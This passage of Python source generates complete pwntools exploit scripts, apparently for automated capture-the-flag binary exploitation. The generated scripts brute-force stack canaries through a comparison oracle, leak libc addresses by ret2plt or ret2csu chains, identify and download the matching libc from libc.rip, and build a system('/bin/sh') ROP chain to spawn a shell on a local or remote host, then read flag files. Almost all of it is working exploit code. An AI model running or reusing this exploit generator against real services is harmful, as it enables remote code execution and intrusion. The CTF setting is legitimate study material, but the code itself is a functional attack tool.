        "{OFFSET - 0x10: CANARY, OFFSET - 0x8: 0, OFFSET: align + p64(pop_rdi) + p64(binsh) + p64(system_addr)}"
        if canary
        else "{OFFSET: align + p64(pop_rdi) + p64(binsh) + p64(system_addr)}"
    )
    # Wide-argument csu machinery: emitted only for PIE targets so the pinned
    # non-PIE script stays byte-identical (the default renders the original
    # text at every widened interpolation point).
    csu_helpers_src = _CSU_WIDE_HELPERS_SRC if wide_csu else ""
    stage1_gate_src = _CSU_WIDE_GATE_SRC if wide_csu else _CSU_CLASSIC_GATE_SRC
    csu_unit_src = (
        (_CSU_WIDE_UNIT_TPL if wide_csu else _CSU_CLASSIC_UNIT_TPL)
        .replace("@SECOND@", second_leak_csu_src)
        .replace("@REENTRY@", reentry_src)
        .replace("@FLAT1@", flat1_csu_src)
    )
    strike_src = (_CSU_WIDE_STRIKE_TPL if wide_csu else _CSU_CLASSIC_STRIKE_TPL).replace("@FLAT2@", flat2_bin_src)
    strike_send_src = (
        """        try:
            play(payload2, io, False)
        except EOFError:
            die("target closed the connection during the strike stage")
"""
        if canary
        else "        io.send(payload2)\n"
    )
    interact_src = (
        """        # The protocol-aware interaction: the game answers every input with a
        # win/lose line and a y/n continuation (it blocks on getchar()
        # otherwise), so the leak chain is sent with the 'n' continuation to
        # break the loop and return through it; the leak lines are then
        # harvested by length (a GOT leak prints <= 7 chars, the loop's own
        # text is longer).
        try:
            play(payload1, io, False)
            addr = None
            for _ in range(8):
                line = io.recvline(timeout=5).rstrip(b"\\n")
                if not line:
                    break
                if 1 <= len(line) <= 7:
                    addr = int.from_bytes(line.ljust(8, b"\\x00"), "little")
                    print("LEAK:", hex(addr))
                    break
            if addr is None:
                die("no libc-shaped leak line after the leak chain (the chain crashed or the protocol desynced)")
            addr2 = None
            if SECOND_FN:
                line = io.recvline(timeout=5).rstrip(b"\\n")
                if 1 <= len(line) <= 7:
                    addr2 = int.from_bytes(line.ljust(8, b"\\x00"), "little")
                    print("LEAK2:", hex(addr2), "(" + SECOND_FN + ")")
        except EOFError:
            die("target closed the connection during the leak stage")
"""
        if canary
        else """        # Drain whatever startup banner the target prints before it ever reads
        # our input, so the leak isn't buried in unrelated text: every x86-64
        # Linux user-space address is < 2**47, so puts() null-terminates the
        # leaked pointer at its first always-zero byte (index 6) and emits
        # exactly the low 6 bytes followed by its own newline - nothing more.
        io.recv(timeout=0.5)
        io.send(payload1)
        time.sleep(0.4)
        data = (io.recv(timeout=2) or b"") + (io.recv(timeout=1) or b"")
        lines = [l for l in data.split(b"\\n") if l]
        if not lines or not (1 <= len(lines[0]) <= 7):
            print("no libc-shaped leak found in:", data[:200])
            sys.exit(1)
        addr = int.from_bytes(lines[0].ljust(8, b"\\x00"), "little")
        print("LEAK:", hex(addr))
        addr2 = None
        if SECOND_FN and len(lines) > 1 and 1 <= len(lines[1]) <= 7:
            addr2 = int.from_bytes(lines[1].ljust(8, b"\\x00"), "little")
            print("LEAK2:", hex(addr2), "(" + SECOND_FN + ")")
"""
    )
    stage0_src = (
        ""
        if not canary
        else f"""        # ---- stage 0: the memcmp-oracle byte brute. The compare length is
        # strlen(input), attacker-controlled via an embedded null, so each
        # probe writes the same anchor bytes into the input and the secret
        # region (the compare matches by construction at every position below
        # the candidate) and tests exactly one candidate byte at the first
        # unanchored position - the byte under test is the untouched original,
        # one past the payload's end. The canary's bytes 1..7 come first (byte
        # 0 is the standard 0x00, never brute-forced); when served, the return
        # address's low 6 bytes follow (the payload clobbers canary+rbp, both
        # restored in the strike payloads). A true 0x00 byte is unfindable, so
        # a failed round reconnects - a fresh connection gets a fresh canary -
        # and is recorded per attempt, never masked as a crash.
        PROMPT = ({protocol["prompt"]!r}).encode() + b"\\n"
        WIN_M = ({protocol["win"]!r}).encode()
        LOSE_M = ({protocol["lose"]!r}).encode()
        CONT = ({protocol["cont"]!r}).encode() + b"\\n"
        INPUT_SIZE = {offset - 0x20}
        RET_SITE = {ret_site!r}
        CANARY = PIE_LEAK = None

        def play(payload, io, nxt=True):
            io.sendafter(PROMPT, payload, timeout=10)
            line = io.recvline(timeout=10)
            if WIN_M not in line and LOSE_M not in line:
                die("prompt protocol desync: neither the win nor the lose marker in " + repr(line[:60]))
            io.sendafter(CONT, b"y" if nxt else b"n", timeout=10)
            return WIN_M in line

        def probe(padding, prefix, block, cand):
            guess = prefix + block + bytes([cand]) + b"\\x00"
            guess += b"A" * ((-len(guess)) % 8)
            payload = padding + guess
            payload += b"A" * (INPUT_SIZE - len(payload))
            return payload + padding + prefix + block

        def brute(io, padding, prefix, block_len):
            block = b""
            for _pos in range(block_len):
                found = None
                for c in range(1, 256):
                    io.sendafter(PROMPT, probe(padding, prefix, block, c), timeout=10)
                    line = io.recvline(timeout=10)
                    won = WIN_M in line
                    if not line or (not won and LOSE_M not in line):
                        return None  # desynced or closed stream - retry on a fresh connection
                    # the y/n continuation is answered after EVERY probe - the
                    # game blocks on getchar() otherwise, and the next probe
                    # would be swallowed as the continuation answer (its first
                    # byte is not 'y', so the loop would break and exit)
                    io.sendafter(CONT, b"y", timeout=10)
                    if won:
                        found = c
                        break
                if found is None:
                    return None  # a true 0x00 byte at this position is unfindable
                block += bytes([found])
            return block

        for attempt in range(1, 11):
            if attempt > 1:
                io.close()
                io = remote(HOST, PORT) if PORT else process(exe)
            try:
                canary_b = brute(io, b"A" * ((OFFSET - 0x10) - INPUT_SIZE), b"A", 7)
                if canary_b is None:
                    print("ATTEMPT:", attempt)
                    continue
                if PORT:
                    ret_b = brute(io, b"A" * (OFFSET - INPUT_SIZE), b"", 6)
                    if ret_b is None:
                        print("ATTEMPT:", attempt)
                        continue
                    PIE_LEAK = int.from_bytes(ret_b + b"\\x00\\x00", "little")
                    print("PIE_LEAK:", hex(PIE_LEAK))
                CANARY = int.from_bytes(b"\\x00" + canary_b, "little")
                print("CANARY:", hex(CANARY))
                break
            except Exception:
                print("ATTEMPT:", attempt)
                continue
        else:
            die("the memcmp-oracle byte brute never completed a full leak on 10 fresh connections "
                "(a canary/ret byte is 0x00 or the protocol desynced)")

        if not PORT:
            # the brute may have reconnected (a fresh child): re-read its maps
            # so the PIE base and the libc identification match the surviving
            # process the stages run against
            LIBS = io.libs()
"""
    )

    body = f"""
        import gzip, json, os, sys, time, urllib.request
        from pwn import context, process, remote, ELF, ROP, flat, p64

        context.update(arch="amd64", log_level="warning")
        exe = {path!r}
        HOST, PORT = {host!r}, {port}
        OFFSET = {offset}
        LEAK_FN = {leak_fn!r}
        SECOND_FN = {second_fn!r}

        # CTF convention: the flag sits next to the target. The spawned shell
        # inherits this script's cwd, so run the target from its own directory
        # and the final `cat flag*` finds it.
        if not PORT and "/" in exe:
            os.chdir(exe.rsplit("/", 1)[0])

        # The classic __libc_csu_init gadget pair, as gcc's fixed codegen encodes
        # it. Byte-pattern search over the executable segments, not a
        # gadget-dump scan: the dump dedups/quirks exactly the overlapping
        # decodes these bytes produce (pop r15; ret hides a pop rdi; ret).
        CSU_POP = b"\\x5b\\x5d\\x41\\x5c\\x41\\x5d\\x41\\x5e\\x41\\x5f\\xc3"
        #   pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret
        CSU_CALL = (
            b"\\x4c\\x89\\xea\\x4c\\x89\\xf6\\x44\\x89\\xff\\x41\\xff\\x14\\xdc"
            b"\\x48\\x83\\xc4\\x08\\x5b\\x5d\\x41\\x5c\\x41\\x5d\\x41\\x5e\\x41\\x5f\\xc3"
        )
        #   mov rdx, r13; mov rsi, r14; mov edi, r15d; call [r12+rbx*8];
        #   add rsp, 8; pop rbx; pop rbp; pop r12..r15; ret

        elf = ELF(exe, checksec=False)

        def die(msg):
            print("GADGET_ERROR:", msg)
            sys.exit(1)

{bundled_pre_src}        {spawn_src}
        # The child's own memory map: exe load base for PIE, and (locally) the
        # exact libc file the child actually linked - identification without
        # guessing. A remote target exposes none of this.
        LIBS = {{}} if PORT else io.libs()
{stage0_src}
        # PIE: every chain address in a PIE ELF is link-time until the load base
        # is known. A local child's base is readable from its own maps; a remote
        # target offers nothing to read and there is no pre-interaction leak.
{pie_block_src}

        exec_ranges = [
            (s.header.p_vaddr + elf.address, s.header.p_vaddr + s.header.p_filesz + elf.address)
            for s in elf.segments
            if s.header.p_flags & 1
        ]

        def find_in_exec(pat):
            for va in elf.search(pat):
                if any(lo <= va < hi for lo, hi in exec_ranges):
                    return va
            return None

{csu_helpers_src}        # Stage 1: ret2plt leak of LEAK_FN's own resolved GOT entry (plus a
        # second GOT entry when a second leak-capable import exists - one
        # symbol's low 12 bits matches dozens of libc builds on libc.rip, two
        # pin it down; a leak whose low byte is 0x00 prints as an empty line
        # and is simply unrecoverable through puts, so the second leak is
        # best-effort), then return into main() to replay the overflow for
        # stage 2. The direct chain is built manually from the binary's own
        # pop-rdi gadget - pwntools' ROP.call solver has been observed to emit
        # broken chains (pop-rbp "adjust" filler, dangling calls) as soon as a
        # second call is chained. Without a register-setting gadget, fall back
        # to a ret2csu-style chain when the binary carries the csu pair; else
        # fail with the routing an analyst needs.
        pop_rdi = ret_gadget = None
        try:
            finder = ROP(elf)
            pop_rdi = finder.find_gadget(["pop rdi", "ret"])[0]
            ret_gadget = finder.find_gadget(["ret"])[0]
            seq = [pop_rdi, elf.got[LEAK_FN], elf.plt[LEAK_FN]]
{second_leak_direct_src}            seq.append({reentry_src})
            payload1 = flat({flat1_direct_src})
            slots1 = len(seq)
            print("TECHNIQUE:", "direct")
        except Exception:
            pop_addr = find_in_exec(CSU_POP)
            call_addr = find_in_exec(CSU_CALL)
{stage1_gate_src}            # csu: r12 = &GOT slot so call [r12+rbx*8] invokes the function
            # itself, edi = its low 32 bits (exact on non-PIE, enforced above),
            # and rdx/rsi are don't-care for puts. The call gadget's tail cleans
            # up the stack (add rsp, 8; pop rbx..r15; ret) so units simply
            # concatenate; rbx=0 selects the slot, rbp=1 (the classic padding).
{csu_unit_src}
{interact_src}
{bundled_reset_src}{bundled_src}        # Identification. Locally the child's own maps name the exact libc file
        # it linked - verify it against the leak and use it directly (exact,
        # offline). Remotes fall back to libc-database's technique (match the
        # low 12 bits of the leaked addresses, two symbols to disambiguate) and
        # download the matching build.
{ident_reset_src}        if libc is None and _env_bases and _env_bases.get("libc_base") and _env_bases.get("libc_path"):
            try:
                cand = ELF(_env_bases["libc_path"], checksec=False)
                off = cand.symbols.get(LEAK_FN)
                if off is not None and addr - off == _env_bases["libc_base"]:
                    cand.address = _env_bases["libc_base"]
                    libc, libc_base, libc_id = cand, _env_bases["libc_base"], "serve-measured"
                    print("LIBC: serve-measured base:", hex(libc_base))
            except Exception as e:
                print("ENV_LIBC_FAIL:", repr(e))
        for p, b in LIBS.items():
            name = p.rsplit("/", 1)[-1]
            if not name.startswith("libc"):
                continue
            try:
                cand = ELF(p, checksec=False)
                off = cand.symbols.get(LEAK_FN)
            except Exception:
                continue
            if off and b + off == addr and (addr2 is None or b + cand.symbols.get(SECOND_FN, -1) == addr2):
                # Rebase immediately: with address set, symbols/search/ROP all
                # report runtime addresses - mixing rebased and file-offset
                # values is how strike chains end up jumping to unmapped memory.
                cand.address = b
                libc, libc_base, libc_id = cand, b, name
                print("LIBC:", name, "base:", hex(b), "(local child libc)")
                break

        def post(url, body):
            req = urllib.request.Request(
                url,
                data=json.dumps(body).encode(),
                headers={{"Content-Type": "application/json"}},
                method="POST",
            )
            with urllib.request.urlopen(req, timeout=10) as r:
                return json.loads(r.read())

        if libc is None:
            try:
                sym_q = {{LEAK_FN: "%03x" % (addr & 0xfff)}}
                if addr2 is not None:
                    sym_q[SECOND_FN] = "%03x" % (addr2 & 0xfff)
                found = post("https://libc.rip/api/find", {{"symbols": sym_q}})
                ids = sorted({{c["id"] for c in found if c.get("id")}})
            except Exception as e:
                print("libc.rip lookup failed:", e)
                sys.exit(1)
            if len(ids) != 1:
                print("libc identification ambiguous or failed:", ids)
                sys.exit(1)
            try:
                info = post("https://libc.rip/api/libc/" + ids[0], {{"symbols": [LEAK_FN, "system", "str_bin_sh"]}})
                syms = {{k: int(v, 16) for k, v in info["symbols"].items()}}
                libc_base = addr - syms[LEAK_FN]
                if addr2 is not None and addr2 - syms.get(SECOND_FN, 0) != libc_base:
                    print("second leak contradicts the identified libc build")
                    sys.exit(1)
                blob = urllib.request.urlopen(info["downloadUrl"], timeout=30).read()
                if blob[:2] == b"\\x1f\\x8b":
                    blob = gzip.decompress(blob)
                libc = ELF(data=blob, checksec=False)
                libc.address = libc_base
                libc_id = ids[0]
                print("LIBC:", ids[0], "base:", hex(libc_base))
            except SystemExit:
                raise
            except Exception as e:
                print("libc download failed:", repr(e))
                sys.exit(1)

        # Stage 2: system("/bin/sh"). Build the chain from the identified libc
        # itself (every build carries a bare ret, a pop rdi; ret, and "/bin/sh"),
        # so the strike no longer depends on the target binary owning any
        # gadget; fall back to the binary's own gadgets if that fails.
        # libc is rebased (address=libc_base) everywhere: symbols, search and
        # ROP gadgets all report runtime addresses - never add libc.base again.
        #
        # Stack alignment for system()'s internal movaps: the leak chain leaves
        # main() re-entered at rsp == buf_frame+8+8*slots1, and a fresh walk
        # down to system() preserves that parity - so system() lands 16-byte
        # aligned (rsp == 8 mod 16 at entry) exactly when slots1 is ODD. Pad
        # with one bare ret when slots1 is even. (The old fixed leading ret was
        # tuned for a one-leak chain and crashed the two-leak shape.)
        system_addr = libc.symbols.get("system")
        payload2 = None
        try:
            strike = ROP(libc)
            ret = strike.find_gadget(["ret"])[0]
            pop_rdi_l = strike.find_gadget(["pop rdi", "ret"])[0]
            binsh = next(libc.search(b"/bin/sh\\x00"))
            align = p64(ret) if slots1 % 2 == 0 else b""
            payload2 = flat({flat2_libc_src})
            print("STRIKE:", "libc-gadget")
        except Exception as e:
            print("LIBC_STRIKE_FAIL:", repr(e))
        if payload2 is None:
{strike_src}
{strike_send_src}        time.sleep(0.3)
        io.sendline(b"cat flag* 2>/dev/null || cat /flag* 2>/dev/null; echo DONE")
        out = b""
        try:
            out = io.recvrepeat(timeout=3)
        except Exception:
            pass
        sys.stdout.buffer.write(out)
    """
    return textwrap.dedent(body).strip() + "\n"
